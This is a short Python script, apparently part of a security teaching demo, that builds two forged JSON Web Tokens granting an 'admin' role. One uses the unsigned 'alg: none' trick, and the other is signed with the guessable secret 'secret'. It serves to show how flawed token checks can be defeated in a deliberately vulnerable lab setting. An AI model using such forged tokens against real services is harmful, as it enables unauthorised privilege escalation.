#!/usr/bin/env python3
"""Generate the Demo 1 forged tokens for vulnerable mode."""

import base64
import hashlib
import hmac
import json


def b64(obj: dict) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def main() -> None:
    none_token = f"{b64({'alg': 'none', 'typ': 'JWT'})}.{b64({'username': 'student', 'role': 'admin'})}."

    header = b64({"alg": "HS256", "typ": "JWT"})
    payload = b64({"username": "student", "role": "admin", "exp": 1})
    signing_input = f"{header}.{payload}"
    signature = base64.urlsafe_b64encode(
        hmac.new(b"secret", signing_input.encode(), hashlib.sha256).digest()
    ).rstrip(b"=").decode()
    weak_token = f"{signing_input}.{signature}"

    print(f"alg:none token:   {none_token}")
    print(f"weak-secret token: {weak_token}")


if __name__ == "__main__":
    main()
